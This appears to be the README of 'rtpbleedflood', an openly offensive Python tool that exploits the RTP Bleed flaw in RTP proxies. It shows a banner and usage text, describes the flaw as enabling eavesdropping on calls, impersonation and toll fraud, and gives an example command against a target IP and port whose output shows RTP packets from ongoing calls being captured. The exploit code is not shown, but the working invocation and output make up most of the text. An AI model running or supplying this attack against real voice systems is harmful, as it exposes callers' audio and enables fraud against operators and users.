# Usage #
```
$ python3 rtpbleedflood.py -h

usage: rtpbleedflood.py [-h] -i IPADDR -p PORT


██████╗░████████╗██████╗░  ██████╗░██╗░░░░░███████╗███████╗██████╗░  ███████╗██╗░░░░░░█████╗░░█████╗░██████╗░
██╔══██╗╚══██╔══╝██╔══██╗  ██╔══██╗██║░░░░░██╔════╝██╔════╝██╔══██╗  ██╔════╝██║░░░░░██╔══██╗██╔══██╗██╔══██╗
██████╔╝░░░██║░░░██████╔╝  ██████╦╝██║░░░░░█████╗░░█████╗░░██║░░██║  █████╗░░██║░░░░░██║░░██║██║░░██║██║░░██║
██╔══██╗░░░██║░░░██╔═══╝░  ██╔══██╗██║░░░░░██╔══╝░░██╔══╝░░██║░░██║  ██╔══╝░░██║░░░░░██║░░██║██║░░██║██║░░██║
██║░░██║░░░██║░░░██║░░░░░  ██████╦╝███████╗███████╗███████╗██████╔╝  ██║░░░░░███████╗╚█████╔╝╚█████╔╝██████╔╝
╚═╝░░╚═╝░░░╚═╝░░░╚═╝░░░░░  ╚═════╝░╚══════╝╚══════╝╚══════╝╚═════╝░  ╚═╝░░░░░╚══════╝░╚════╝░░╚════╝░╚═════╝░

    █▀█ █▀▀ █▀█ █▀▀ █░░ █░█ ▀▄▀
BY  █▀▀ ██▄ █▀▀ ██▄ █▄▄ █▄█ █░█

 -= Exploit the RTP Bleed vulnerability sending RTP streams =-

optional arguments:
  -h, --help              show this help message and exit
  -i IPADDR, --ip IPADDR  Target IP address
  -p PORT, --port PORT    Port number to flood


The RTP bleed Bug is a serious vulnerability in a number of RTP proxies. This weakness allows
malicious users to inject and receive RTP streams of ongoing calls without needing to be positioned
as man-in-the-middle. This may lead to eavesdropping of audio calls, impersonation and possibly cause
toll fraud by redirecting ongoing calls.

More info about the vulnerability: https://www.rtpbleed.com/
```

# Example #
```
$ python3 rtpbleedflood.py -i 192.168.1.1 -p 10070

[!] Target IP: 192.168.1.1
[!] Target port: 10070

[+] Sending RTP packets to 192.168.1.1:10070
received 172 bytes from target port 10070 Seq number 32138
received 172 bytes from target port 10070 Seq number 32139
received 172 bytes from target port 10070 Seq number 32140
received 172 bytes from target port 10070 Seq number 32147
received 172 bytes from target port 10070 Seq number 32149
received 172 bytes from target port 10070 Seq number 32150
received 172 bytes from target port 10070 Seq number 32151
received 172 bytes from target port 10070 Seq number 32152
received 172 bytes from target port 10070 Seq number 32153
received 172 bytes from target port 10070 Seq number 32154
received 172 bytes from target port 10070 Seq number 32155
received 172 bytes from target port 10070 Seq number 32156
received 172 bytes from target port 10070 Seq number 32157
received 172 bytes from target port 10070 Seq number 32158
received 172 bytes from target port 10070 Seq number 32159
received 172 bytes from target port 10070 Seq number 32160
received 172 bytes from target port 10070 Seq number 32161
received 172 bytes from target port 10070 Seq number 32162
received 172 bytes from target port 10070 Seq number 32164
received 172 bytes from target port 10070 Seq number 32165
received 172 bytes from target port 10070 Seq number 32166
received 172 bytes from target port 10070 Seq number 32167
received 172 bytes from target port 10070 Seq number 32178
received 172 bytes from target port 10070 Seq number 32179
received 172 bytes from target port 10070 Seq number 32180
received 172 bytes from target port 10070 Seq number 32181
received 172 bytes from target port 10070 Seq number 32182
received 172 bytes from target port 10070 Seq number 32183
received 172 bytes from target port 10070 Seq number 32184
received 172 bytes from target port 10070 Seq number 32185
received 172 bytes from target port 10070 Seq number 32187
received 172 bytes from target port 10070 Seq number 32188
received 172 bytes from target port 10070 Seq number 32189
```